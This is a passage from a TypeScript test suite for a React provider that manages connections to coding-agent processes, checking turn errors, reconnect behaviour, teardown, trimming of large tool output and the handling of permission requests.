      code: "turn_failed_empty_hook",
    })
    expect(h.toastError).toHaveBeenCalledWith(
      "backendErrors.turnFailedEmptyHook",
      expect.objectContaining({
        id: expect.stringMatching(/^acp-turn-failure:spawned-conn:/),
      })
    )
  })

  it("reads a rejected prompt's own message, without the backend's prefix", async () => {
    const handlers = await promptingOwner()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "error",
      message: "ACP protocol error: API key expired.",
      agent_type: "cline",
      code: null,
    })
    expect(lineOf()).toEqual([
      { type: "turn_error", message: "API key expired.", fromAgent: true },
    ])
  })

  it("adds nothing for a turn that ended early with output", async () => {
    const handlers = await promptingOwner()
    for (const [seq, code] of [
      [2, "turn_failed_refusal"],
      [3, "turn_failed_max_turn_requests"],
    ] as const) {
      emitAcpEvent(handlers, {
        seq,
        connection_id: "spawned-conn",
        type: "error",
        message: "ended early",
        agent_type: "claude_code",
        code,
      })
    }
    expect(lineOf()).toEqual([])
  })

  // Reasoning can use the whole output limit, so the turn may hold no reply at
  // all: without the line it would end on a collapsed thought (issue #1567).
  it("closes a turn cut off at the output token limit", async () => {
    const handlers = await promptingOwner()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "error",
      message: "cut off",
      agent_type: "pi",
      code: "turn_failed_max_tokens",
    })
    expect(lineOf()).toEqual([
      {
        type: "turn_error",
        message: "backendErrors.turnFailedMaxTokens",
        fromAgent: false,
      },
    ])
  })

  it("adds nothing outside a turn", async () => {
    const handlers = await promptingOwner()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
    })
    const before = h.store!.getConnection(TAB)!.liveMessage
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_failure",
      record: failureRecord(1, "error", "Session-scoped failure"),
    })
    expect(h.store!.getConnection(TAB)!.liveMessage).toBe(before)
  })
})

describe("AcpConnectionsProvider AIR async tasks", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  it("merges partial deltas into one row and refuses to create from a progress tick", async () => {
    const handlers = await connectOwner()
    // Progress for an unannounced task: its identity frame was missed, so a
    // placeholder row would be worse than none.
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: { task_id: "ghost", spawned: false, state: "running" },
    })
    expect(h.store!.getConnection(TAB)?.asyncTasks).toHaveLength(0)

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: {
        task_id: "t1",
        spawned: true,
        name: "pnpm test",
        task_type: "shell",
        description: "pnpm test --watch",
        show_in_transcript: true,
        can_stop: true,
      },
    })
    // Absent fields must leave the announced identity alone.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: {
        task_id: "t1",
        spawned: false,
        last_tool_name: "Bash",
        output_file_path: "/tmp/tasks/t1.output",
      },
    })

    const tasks = h.store!.getConnection(TAB)?.asyncTasks ?? []
    expect(tasks).toHaveLength(1)
    expect(tasks[0]).toMatchObject({
      task_id: "t1",
      name: "pnpm test",
      task_type: "shell",
      state: "running",
      last_tool_name: "Bash",
      output_file_path: "/tmp/tasks/t1.output",
    })

    // Settled rows are RETAINED — the adapter revises a finished task (a late
    // output path, or correcting a best-effort `stopped` into the real
    // outcome), and an evicted row would come back nameless.
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: { task_id: "t1", spawned: false, state: "completed" },
    })
    const settled = h.store!.getConnection(TAB)?.asyncTasks ?? []
    expect(settled).toHaveLength(1)
    expect(settled[0]).toMatchObject({ state: "completed", name: "pnpm test" })
  })

  // A fork attaches to a NEW session id. The old session's tasks can never
  // settle again — the adapter publishes their terminal frames on the id the
  // connection has left — so the backend drops its table and this reducer has
  // to follow. It can't wait for a snapshot to do it: an empty snapshot table
  // reads as "nothing to say", not "clear yours".
  it("drops task rows when the session id changes, but not on a replay", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "s1",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: { task_id: "t1", spawned: true, name: "watch", can_stop: true },
    })
    expect(h.store!.getConnection(TAB)?.asyncTasks).toHaveLength(1)

    // Re-announcing the SAME id is a replay, not a fork.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "s1",
    })
    expect(h.store!.getConnection(TAB)?.asyncTasks).toHaveLength(1)

    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "s2",
    })
    expect(h.store!.getConnection(TAB)?.asyncTasks).toHaveLength(0)
  })
})

// The composer's connection-status popover. Unlike `reapplyConfig` (live owners
// only), this has to work from EVERY state the icon can show — including the
// states where the store holds no entry at all.
describe("AcpConnectionsProvider reconnect (status-icon button)", () => {
  async function connectOwner() {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
  }

  it("restarts a live owner with the same identity", async () => {
    await connectOwner()
    h.acpConnect.mockResolvedValue("respawned-conn")

    let result: boolean | undefined
    await act(async () => {
      result = await h.actions!.reconnect(TAB)
    })

    expect(result).toBe(true)
    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn")
    // Same agent / cwd / session — the point is a fresh PROCESS, not new params,
    // which is exactly what connect()'s "nothing changed" fast path would skip.
    expect(h.acpConnect).toHaveBeenLastCalledWith(
      "claude_code",
      "/tmp/x",
      "sess-1",
      undefined,
      {},
      42
    )
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("respawned-conn")
  })

  it("rebuilds even when the backend no longer knows the connection", async () => {
    await connectOwner()
    // The single most important case for this button: the agent process is
    // already gone (reaped by another window, crashed, backend restarted), so
    // the teardown 404s. That must not abort the respawn.
    h.acpDisconnect.mockRejectedValue(new Error("Connection not found"))
    h.acpConnect.mockResolvedValue("respawned-conn")

    let result: boolean | undefined
    await act(async () => {
      result = await h.actions!.reconnect(TAB)
    })

    expect(result).toBe(true)
    expect(h.acpConnect).toHaveBeenLastCalledWith(
      "claude_code",
      "/tmp/x",
      "sess-1",
      undefined,
      {},
      42
    )
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("respawned-conn")
  })

  it("reconnects a tab whose connection is gone entirely", async () => {
    await connectOwner()
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    h.acpConnect.mockClear()
    h.acpDisconnect.mockClear()

    let result: boolean | undefined
    await act(async () => {
      result = await h.actions!.reconnect(TAB)
    })

    expect(result).toBe(true)
    // Nothing to tear down — the params come from what connect() recorded.
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.acpConnect).toHaveBeenCalledWith(
      "claude_code",
      "/tmp/x",
      "sess-1",
      undefined,
      {},
      42
    )
  })

  it("reconnects after a connect that never produced a connection", async () => {
    // The `error` state the icon shows for an agent that failed its preflight:
    // no store entry was ever created, so only the recorded params survive.
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "claude_code",
      enabled: true,
      available: false,
      installed_version: null,
      host_tools_agent_mode: false,
      is_acp_adapter: true,
    })
    await mountProvider()
    await act(async () => {
      await h
        .actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
        .catch(() => {})
    })
    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.actions!.getReconnectInfo(TAB)).toEqual({
      agentType: "claude_code",
      workingDir: "/tmp/x",
      sessionId: "sess-1",
    })

    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "claude_code",
      enabled: true,
      available: true,
      installed_version: "1.0.0",
      host_tools_agent_mode: false,
      is_acp_adapter: true,
    })
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await act(async () => {
      await h.actions!.reconnect(TAB)
    })

    expect(h.acpConnect).toHaveBeenCalledWith(
      "claude_code",
      "/tmp/x",
      "sess-1",
      undefined,
      {},
      42
    )
  })

  it("re-attaches a viewer without killing the owner's agent", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "owner-conn",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.store!.getConnection(TAB)?.isViewer).toBe(true)

    await act(async () => {
      await h.actions!.reconnect(TAB)
    })

    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)?.isViewer).toBe(true)
  })

  it("is a no-op for a key that was never connected", async () => {
    await mountProvider()

    expect(h.actions!.getReconnectInfo(TAB)).toBeNull()
    let result: boolean | undefined
    await act(async () => {
      result = await h.actions!.reconnect(TAB)
    })

    expect(result).toBe(false)
    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("refuses a delegation child — the broker owns its lifetime", async () => {
    await mountProvider()
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: "child-conn",
        parentConnectionId: "parent-conn",
        parentToolUseId: "tool-1",
        agentType: "claude_code",
      })
    })
    expect(h.store!.getConnection("child-conn")?.isDelegationChild).toBe(true)

    let result: boolean | undefined
    await act(async () => {
      result = await h.actions!.reconnect("child-conn")
    })

    expect(result).toBe(false)
    expect(h.actions!.getReconnectInfo("child-conn")).toBeNull()
    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("forgets remembered params on disconnectAll, so a recycled key can't resurrect the old session", async () => {
    await connectOwner()
    await act(async () => {
      await h.actions!.disconnectAll()
    })

    expect(h.actions!.getReconnectInfo(TAB)).toBeNull()
  })

  it("still rebuilds when a connect for the same key is already in flight", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()

    let releaseConnect: (connectionId: string) => void = () => {}
    h.acpConnect.mockImplementationOnce(
      () =>
        new Promise<string>((resolve) => {
          releaseConnect = resolve
        })
    )

    let firstConnect: Promise<void> | undefined
    await act(async () => {
      firstConnect = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1",
        42
      )
      await Promise.resolve()
    })

    // The state users actually click this button in: the connect is HUNG, so
    // there is no store entry to tear down and the params are identical.
    // connect() parks a same-parameter request as pending and its `finally`
    // then drops it as a duplicate — so this used to spin the button once and
    // change nothing at all.
    h.acpConnect.mockResolvedValue("respawned-conn")
    let reconnectResult: Promise<boolean> | undefined
    await act(async () => {
      reconnectResult = h.actions!.reconnect(TAB)
      await Promise.resolve()
    })

    await act(async () => {
      releaseConnect("spawned-conn")
      await firstConnect
      await reconnectResult
    })

    expect(await reconnectResult).toBe(true)
    // Waited for the hung attempt to settle, then rebuilt what it produced.
    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn")
    expect(h.acpConnect).toHaveBeenLastCalledWith(
      "claude_code",
      "/tmp/x",
      "sess-1",
      undefined,
      {},
      42
    )
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("respawned-conn")
  })

  it("gives the button back when the in-flight connect never answers", async () => {
    vi.useFakeTimers()
    try {
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      await mountProvider()
      // Never resolves: a wedged IPC, which is a state users click Reconnect
      // from. Waiting on it unbounded would spin the button forever.
      h.acpConnect.mockImplementationOnce(() => new Promise<string>(() => {}))
      await act(async () => {
        void h
          .actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
          .catch(() => {})
        await Promise.resolve()
      })

      let settled: boolean | undefined
      const pending = h.actions!.reconnect(TAB).then((r) => {
        settled = r
        return r
      })
      await act(async () => {
        await vi.advanceTimersByTimeAsync(15_000)
      })
      await act(async () => {
        await pending
      })

      // Reports "nothing happened" rather than hanging — the user can retry.
      expect(settled).toBe(false)
    } finally {
      vi.useRealTimers()
    }
  })

  it("resumes a session known only from a snapshot hydrate (cold attach)", async () => {
    // The event that carries the sessionId fired BEFORE this client attached,
    // so it is never replayed — the snapshot is the only place identity
    // appears, and it lands on the store entry alone.
    h.denormalizeSnapshot.mockReturnValue({
      connectionId: "spawned-conn",
      status: "connected",
      sessionId: "snapshot-session",
      modes: null,
      configOptions: null,
      availableCommands: null,
      usage: null,
      liveMessage: null,
      pendingPermission: null,
      pendingAskQuestion: null,
      pendingUserMessage: null,
      promptCapabilities: null,
      selectorsReady: false,
      supportsFork: false,
      configStale: false,
      configStaleKind: null,
      lastError: null,
      eventSeq: 7,
      activeDelegations: [],
      delegatedChildren: [],
    })
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", undefined, 42)
    })
    hydrateSnapshot(latestAttachHandlers(), {
      event_seq: 7,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)?.sessionId).toBe("snapshot-session")

    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    expect(h.actions!.getReconnectInfo(TAB)?.sessionId).toBe("snapshot-session")

    h.acpConnect.mockClear()
    await act(async () => {
      await h.actions!.reconnect(TAB)
    })

    expect(h.acpConnect).toHaveBeenCalledWith(
      "claude_code",
      "/tmp/x",
      "snapshot-session",
      undefined,
      {},
      42
    )
  })

  it("resumes the session the BACKEND minted once the entry is gone", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    // A new conversation connects with no sessionId at all — the backend mints
    // one later, and it only ever lands on the store entry.
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", undefined, 42)
    })
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "minted-1",
    })
    expect(h.store!.getConnection(TAB)?.sessionId).toBe("minted-1")

    // Whatever removes the entry (backend GC via connection_gone, the idle
    // sweep, the unmount cleanup) leaves only the recorded params behind.
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(h.actions!.getReconnectInfo(TAB)?.sessionId).toBe("minted-1")

    h.acpConnect.mockClear()
    await act(async () => {
      await h.actions!.reconnect(TAB)
    })

    // Reconnecting on the request AS ISSUED would pass sessionId undefined —
    // a brand-new ACP session, silently abandoning the conversation's history.
    expect(h.acpConnect).toHaveBeenCalledWith(
      "claude_code",
      "/tmp/x",
      "minted-1",
      undefined,
      {},
      42
    )
  })
})

// The local entry is always released — a stranded one sends the next connect()
// down its "already connected" fast path onto a possibly-dead session — but a
// teardown that did NOT happen must not be reported as one.
describe("AcpConnectionsProvider disconnect teardown confirmation", () => {
  async function connectOwner() {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
  }

  it("counts an already-gone connection as a real teardown", async () => {
    await connectOwner()
    h.acpDisconnect.mockRejectedValue(new Error("connection not found: abc"))

    let confirmed: boolean | undefined
    await act(async () => {
      confirmed = await h.actions!.disconnect(TAB)
    })

    // Nothing is left running, so there is nothing to warn about.
    expect(confirmed).toBe(true)
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })

  it("reports an unconfirmed teardown, and reapplyConfig stops claiming success", async () => {
    await connectOwner()
    // reapplyConfig resumes off the LIVE entry's session, which the backend
    // only supplies here.
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-1",
    })
    // A transport blip, not a missing connection: the agent process may still
    // be alive and still holding the OLD config.
    h.acpDisconnect.mockRejectedValue(new Error("request timed out"))
    h.acpConnect.mockResolvedValue("respawned-conn")

    let applied: boolean | undefined
    await act(async () => {
      applied = await h.actions!.reapplyConfig(TAB)
    })

    // Still reconnected — the user is not left stranded...
    expect(h.acpConnect).toHaveBeenLastCalledWith(
      "claude_code",
      "/tmp/x",
      "sess-1",
      undefined,
      {},
      null
    )
    // ...but the caller must not show an "applied" confirmation for a restart
    // that may have landed right back on the process it meant to replace.
    expect(applied).toBe(false)
  })

  it("confirms an ordinary teardown", async () => {
    await connectOwner()

    let confirmed: boolean | undefined
    await act(async () => {
      confirmed = await h.actions!.disconnect(TAB)
    })

    expect(confirmed).toBe(true)
    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn")
  })
})

// The backend dedups connections by (agent, cwd, session), so a connect can
// hand back a connection this client already holds under another contextKey.
describe("AcpConnectionsProvider abandoned connect tears down only what it created", () => {
  const OTHER_TAB = "conv-1-claude_code-99"

  async function connectFirstOwner() {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    h.acpConnect.mockResolvedValue("live-conn")
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    h.acpDisconnect.mockClear()
  }

  it("spares a REUSED connection the client already owns elsewhere", async () => {
    await connectFirstOwner()
    // A second surface resolves to the SAME backend connection (dedup), and is
    // abandoned before the connect settles — killing it would end the first
    // tab's running turn.
    let resolveConnect: (v: string) => void = () => {}
    h.acpConnect.mockImplementation(
      () =>
        new Promise<string>((res) => {
          resolveConnect = res
        })
    )
    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(
        OTHER_TAB,
        "claude_code",
        "/tmp/x",
        "sess-1"
      )
    })
    await act(async () => {
      await h.actions!.disconnect(OTHER_TAB)
    })
    await act(async () => {
      resolveConnect("live-conn")
      await connectPromise
    })

    expect(h.acpDisconnect).not.toHaveBeenCalled()
    expect(h.store!.getConnection(TAB)?.connectionId).toBe("live-conn")
  })

  it("still tears down a connection the abandoned connect spawned itself", async () => {
    await connectFirstOwner()
    let resolveConnect: (v: string) => void = () => {}
    h.acpConnect.mockImplementation(
      () =>
        new Promise<string>((res) => {
          resolveConnect = res
        })
    )
    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(
        OTHER_TAB,
        "claude_code",
        "/tmp/other",
        "sess-2"
      )
    })
    await act(async () => {
      await h.actions!.disconnect(OTHER_TAB)
    })
    await act(async () => {
      resolveConnect("fresh-conn")
      await connectPromise
    })

    expect(h.acpDisconnect).toHaveBeenCalledWith("fresh-conn")
  })
})

describe("AcpConnectionsProvider retained tool output", () => {
  it.each([
    "opening",
    "repeated opening",
    "replacement",
    "append",
    "unannounced update",
  ])("bounds a large plain-text %s frame", async (route) => {
    const originalRaf = globalThis.requestAnimationFrame
    const originalCancelRaf = globalThis.cancelAnimationFrame
    const frames = new Map<number, FrameRequestCallback>()
    let nextFrame = 0
    vi.stubGlobal("requestAnimationFrame", (callback: FrameRequestCallback) => {
      frames.set(++nextFrame, callback)
      return nextFrame
    })
    vi.stubGlobal("cancelAnimationFrame", (id: number) => frames.delete(id))
    try {
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      })
      const handlers = latestAttachHandlers()
      let seq = 0
      const large = "old output\n".repeat(30_000) + "LATEST"
      const opening = (rawOutput: string | null) =>
        emitAcpEvent(handlers, {
          seq: ++seq,
          connection_id: "spawned-conn",
          type: "tool_call",
          tool_call_id: "large-call",
          title: "Bash",
          kind: "execute",
          status: "in_progress",
          content: null,
          raw_input: '{"command":"build"}',
          raw_output: rawOutput,
        })
      emitAcpEvent(handlers, {
        seq: ++seq,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      })
      if (route === "opening" || route === "repeated opening") {
        if (route === "repeated opening") opening("small")
        opening(large)
      } else {
        if (route !== "unannounced update") opening("small")
        emitAcpEvent(handlers, {
          seq: ++seq,
          connection_id: "spawned-conn",
          type: "tool_call_update",
          tool_call_id: "large-call",
          title: "Bash",
          status: "in_progress",
          content: null,
          raw_input: null,
          raw_output: large,
          raw_output_append: route === "append",
        })
        act(() => {
          const pending = [...frames.values()]
          frames.clear()
          for (const frame of pending) frame(0)
        })
      }
      const connection = h.store!.getConnection(TAB)!
      const block = connection.liveMessage?.content.find(
        (item) =>
          item.type === "tool_call" && item.info.tool_call_id === "large-call"
      )
      const info = block?.type === "tool_call" ? block.info : null
      expect(info).toBeTruthy()
      expect(info?.raw_output_total_bytes).toBe(200_000)
      expect(info?.raw_output_chunks.join("")).toBe(large.slice(-200_000))
      expect(info?.title).toBe("Bash")
      expect(info?.status).toBe("in_progress")
    } finally {
      vi.stubGlobal("requestAnimationFrame", originalRaf)
      vi.stubGlobal("cancelAnimationFrame", originalCancelRaf)
    }
  })
})

describe("AcpConnectionsProvider permission request details", () => {
  it("keeps permission details without retaining out-of-turn tool output", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const handlers = latestAttachHandlers()
    const rawInput = JSON.stringify({ command: "pnpm test", cwd: "/tmp/x" })
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "background-call",
      title: "Bash",
      kind: "execute",
      status: "pending",
      content: "tool output text",
      raw_input: rawInput,
      raw_output: JSON.stringify({ result: "reply".repeat(50_000) }),
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "background-permission",
      tool_call: { toolCallId: "background-call" },
      options: [],
    })
    const connection = h.store!.getConnection(TAB)!
    expect(
      parsePermissionToolCall(connection.pendingPermission?.tool_call)
    ).toMatchObject({ title: "Bash", command: "pnpm test", cwd: "/tmp/x" })
    const cached = connection.outOfTurnToolCalls?.get("background-call")
    expect(cached?.raw_input).toBe(rawInput)
    for (const field of ["content", "raw_output_chunks", "images"]) {
      expect(cached).not.toHaveProperty(field)
    }
  })

  it("keeps only permission details from out-of-turn tool updates", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    const handlers = latestAttachHandlers()
    const rawInput = JSON.stringify({ command: "pnpm lint", cwd: "/tmp/x" })
    const image = { data: "aW1n".repeat(10_000), mime_type: "image/png" }
    // An update for a call never announced creates the entry from the
    // fallbacks; a later update merges into it, keeping the earlier input
    // when it carries none. Neither keeps output, content or images.
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_call_update",
      tool_call_id: "background-update",
      title: null,
      status: "in_progress",
      content: "partial output",
      raw_input: rawInput,
      raw_output: "x".repeat(100_000),
      meta: { claudeCode: { toolName: "Bash" } },
      images: [image],
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "tool_call_update",
      tool_call_id: "background-update",
      title: "Run lint",
      status: "completed",
      content: "final output",
      raw_input: null,
      raw_output: JSON.stringify({ result: "done".repeat(50_000) }),
      images: [image],
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "background-update-permission",
      tool_call: { toolCallId: "background-update" },
      options: [],
    })
    const connection = h.store!.getConnection(TAB)!
    expect(
      parsePermissionToolCall(connection.pendingPermission?.tool_call)
    ).toMatchObject({ title: "Run lint", command: "pnpm lint", cwd: "/tmp/x" })
    expect(connection.outOfTurnToolCalls?.get("background-update")).toEqual({
      tool_call_id: "background-update",
      title: "Run lint",
      kind: "tool",
      raw_input: rawInput,
      meta: { claudeCode: { toolName: "Bash" } },
    })
  })

  it("hydrates a permission request from an existing live tool call input", async () => {
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    const handlers = latestAttachHandlers()
    const rawInput = JSON.stringify({ command: "pnpm test", cwd: "/tmp/x" })

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "call_1",
      title: "Bash",
      kind: "execute",
      status: "pending",
      content: null,
      raw_input: rawInput,
      raw_output: null,
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-1",
      tool_call: {
        kind: "execute",
        status: "pending",
        toolCallId: "call_1",
      },
      options: [],
    })

    const permission = h.store!.getConnection(TAB)!.pendingPermission
    expect(parsePermissionToolCall(permission?.tool_call).title).toBe("Bash")
    expect(parsePermissionToolCall(permission?.tool_call).command).toBe(
      "pnpm test"
    )
    expect(parsePermissionToolCall(permission?.tool_call).cwd).toBe("/tmp/x")
  })

  it("puts an edit's text back into a slimmed permission request", async () => {
    // claude-agent-acp 0.82.0 (AIR), recorded: the approval's `toolCall` is a
    // bare update whose Edit `rawInput` is `{file_path}` alone. The live call
    // carries the rebuilt input (the backend restores it from the diff).
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "toolu_edit",
      title: "Edit src/app.ts",
      kind: "edit",
      status: "pending",
      content: null,
      raw_input: JSON.stringify({
        file_path: "/tmp/x/src/app.ts",
        old_string: "const value = 1;",
        new_string: "const value = 2;",
      }),
      raw_output: null,
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-edit",
      tool_call: {
        toolCallId: "toolu_edit",
        title: "Edit src/app.ts",
        rawInput: { file_path: "/tmp/x/src/app.ts" },
      },
      options: [],
    })

    const parsed = parsePermissionToolCall(
      h.store!.getConnection(TAB)!.pendingPermission?.tool_call
    )
    expect(parsed.fileChanges).toHaveLength(1)
    expect(parsed.fileChanges[0]).toMatchObject({
      path: "/tmp/x/src/app.ts",
      oldText: "const value = 1;",
      newText: "const value = 2;",
    })
  })

  it("tells a sandbox network request by the live call it is about", async () => {
    // claude-agent-acp 0.98.0, recorded: the call is announced first, with
    // its tool name; the request after it names only the host.
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "net-1",
      title: "SandboxNetworkAccess",
      kind: "other",
      status: "pending",
      content: null,
      raw_input: JSON.stringify({ host: "example.com" }),
      raw_output: null,
      meta: { claudeCode: { toolName: "SandboxNetworkAccess" } },
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-net",
      tool_call: {
        toolCallId: "net-1",
        title: "example.com",
        rawInput: { host: "example.com" },
        _meta: { permission: { version: 1, title: "example.com" } },
      },
      options: [],
    })

    const parsed = parsePermissionToolCall(
      h.store!.getConnection(TAB)!.pendingPermission?.tool_call
    )
    expect(parsed.networkHost).toBe("example.com")
    // The request's own block is kept.
    expect(parsed.description).toBe("example.com")
  })

  it("tells a sandbox network request whose call arrives after it", async () => {
    const originalRaf = globalThis.requestAnimationFrame
    const originalCancelRaf = globalThis.cancelAnimationFrame
    vi.stubGlobal("requestAnimationFrame", (cb: FrameRequestCallback) => {
      cb(0)
      return 1
    })
    vi.stubGlobal("cancelAnimationFrame", () => {})

    try {
      await mountProvider()

      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      })

      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "permission_request",
        request_id: "req-net",
        tool_call: {
          toolCallId: "net-1",
          title: "example.com",
          rawInput: { host: "example.com" },
        },
        options: [],
      })
      expect(
        parsePermissionToolCall(
          h.store!.getConnection(TAB)!.pendingPermission?.tool_call
        ).networkHost
      ).toBeNull()

      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "tool_call",
        tool_call_id: "net-1",
        title: "SandboxNetworkAccess",
        kind: "other",
        status: "pending",
        content: null,
        raw_input: JSON.stringify({ host: "example.com" }),
        raw_output: null,
        meta: { claudeCode: { toolName: "SandboxNetworkAccess" } },
      })

      expect(
        parsePermissionToolCall(
          h.store!.getConnection(TAB)!.pendingPermission?.tool_call
        ).networkHost
      ).toBe("example.com")
    } finally {
      vi.stubGlobal("requestAnimationFrame", originalRaf)
      vi.stubGlobal("cancelAnimationFrame", originalCancelRaf)
    }
  })

  it("keeps the tool name of a call announced after its request drew it", async () => {
    // Recorded in a browser against claude-agent-acp 0.98.0: in a turn, the
    // request can reach the store first and draw a placeholder call; the
    // announcement that follows is the only frame naming the tool.
    const originalRaf = globalThis.requestAnimationFrame
    const originalCancelRaf = globalThis.cancelAnimationFrame
    vi.stubGlobal("requestAnimationFrame", (cb: FrameRequestCallback) => {
      cb(0)
      return 1
    })
    vi.stubGlobal("cancelAnimationFrame", () => {})

    try {
      await mountProvider()

      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      })

      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      })
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "permission_request",
        request_id: "req-net",
        tool_call: {
          toolCallId: "net-2",
          title: "example.org",
          rawInput: { host: "example.org" },
        },
        options: [],
      })
      emitAcpEvent(handlers, {
